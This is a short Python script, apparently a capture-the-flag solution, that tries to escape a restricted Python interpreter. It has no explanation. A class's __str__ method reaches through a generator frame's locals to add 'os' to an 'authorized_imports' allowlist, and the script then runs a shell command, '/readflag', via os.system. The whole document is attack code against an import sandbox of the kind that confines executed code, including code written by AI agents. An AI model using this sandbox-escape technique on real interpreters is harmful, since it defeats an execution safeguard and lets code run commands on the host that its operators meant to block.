class Evil:
    def __str__(self):
        g = (x for x in [1])
        g.gi_frame.f_locals["authorized_imports"].append("os")
        return "x"

str(Evil())
import os
os.system("/readflag")
